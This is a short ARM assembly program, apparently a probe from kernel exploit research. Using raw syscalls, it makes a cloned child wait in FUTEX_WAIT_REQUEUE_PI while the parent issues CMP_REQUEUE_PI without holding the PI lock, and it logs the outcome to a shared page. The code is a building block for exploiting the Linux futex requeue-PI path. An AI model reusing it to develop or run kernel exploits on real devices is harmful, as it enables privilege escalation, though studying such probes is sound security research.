.arm
.syntax unified
.global _start
@ c35: THE TARGET PROBE. No parent LOCK_PI. Child parks in FUTEX_WAIT_REQUEUE_PI with a
@   SHORT timeout (300ms) so it cleans itself up and EXITS on its own. Parent requeues once,
@   then polls until the child is gone, then returns. Everything observable in the page.
@ res: 0c mmap 10 clone_ret 14 lockpi(sentinel) 18 requeue 1c child_wait 20 child_mark
@      24 child_ul 28 child_done 2c poll_iters 30 parent_done
_start:
    push {r4-r11, lr}
    mov r0, #0
    movw r1, #0x4000
    mov r2, #3
    mov r3, #0x22
    mvn r4, #0
    mov r5, #0
    stmdb sp!, {r4, r5}
    mov r7, #192
    svc #0
    add sp, sp, #8
    mov r11, r0
    mov r2, #0
    mov r3, #16
1:  str r2, [r11, r2]
    add r2, r2, #4
    subs r3, r3, #1
    bne 1b
    str r11, [r11, #0x0c]
    @ child REQUEUE-PI wait timeout 300ms
    mov r2, #0
    str r2, [r11, #0x100]
    movw r2, #0x11E1
    movt r2, #0x0004
    str r2, [r11, #0x104]
    @ parent step sleep 200ms
    mov r2, #0
    str r2, [r11, #0x110]
    movw r2, #0xF424
    movt r2, #0x0001
    str r2, [r11, #0x114]
    @ poll sleep 100ms
    mov r2, #0
    str r2, [r11, #0x140]
    movw r2, #0x86A0
    movt r2, #0x0005
    str r2, [r11, #0x144]
    mov r2, #-3
    str r2, [r11, #0x14]
    @ clone
    mov r0, #0
    movw r1, #0x0000
    movt r1, #0x0002
    mov r2, #3
    mov r3, #0x22
    mvn r4, #0
    mov r5, #0
    stmdb sp!, {r4, r5}
    mov r7, #192
    svc #0
    add sp, sp, #8
    mov r10, r0
    movw r6, #0x0000
    movt r6, #0x0002
    add r6, r10, r6
    movw r0, #0x0f00
    movt r0, #0x003d
    mov r1, r6
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r7, #120
    svc #0
    str r0, [r11, #0x10]
    cmp r0, #0
    beq child
    @ PARENT
    add r0, r11, #0x110
    mov r1, #0
    mov r7, #162
    svc #0
    @ CMP_REQUEUE_PI(uaddr1=0, op=13, val=0, nr_wake=1, uaddr2=4, val3=0)
    add r0, r11, #0
    mov r1, #13
    mov r2, #0
    mov r3, #1
    add r4, r11, #4
    mov r5, #0
    mov r7, #240
    svc #0
    str r0, [r11, #0x18]
    @ poll up to 40 x 100ms for child_done == 100
    mov r4, #0
poll:
    ldr r5, [r11, #0x28]
    cmp r5, #100
    beq pollend
    add r0, r11, #0x140
    mov r1, #0
    mov r7, #162
    svc #0
    add r4, r4, #1
    cmp r4, #40
    blt poll
pollend:
    str r4, [r11, #0x2c]
    mov r2, #1
    str r2, [r11, #0x30]
    mov r0, r11
    b out
child:
    movw r8, #0xBEEF
    movt r8, #0xDEAD
    str r8, [r11, #0x20]
    @ FUTEX_WAIT_REQUEUE_PI(uaddr1=0, op=9, val=0, timeout=0x100, uaddr2=4, val3=0)
    add r0, r11, #0
    mov r1, #9
    mov r2, #0
    add r3, r11, #0x100
    add r4, r11, #4
    mov r5, #0
    mov r7, #240
    svc #0
    str r0, [r11, #0x1c]
    @ if we acquired the PI lock, unlock it
    add r0, r11, #4
    mov r1, #7
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r5, #0
    mov r7, #240
    svc #0
    str r0, [r11, #0x24]
    mov r8, #100
    str r8, [r11, #0x28]
    mov r0, #0
    mov r7, #1
    svc #0
out:
    pop {r4-r11, pc}
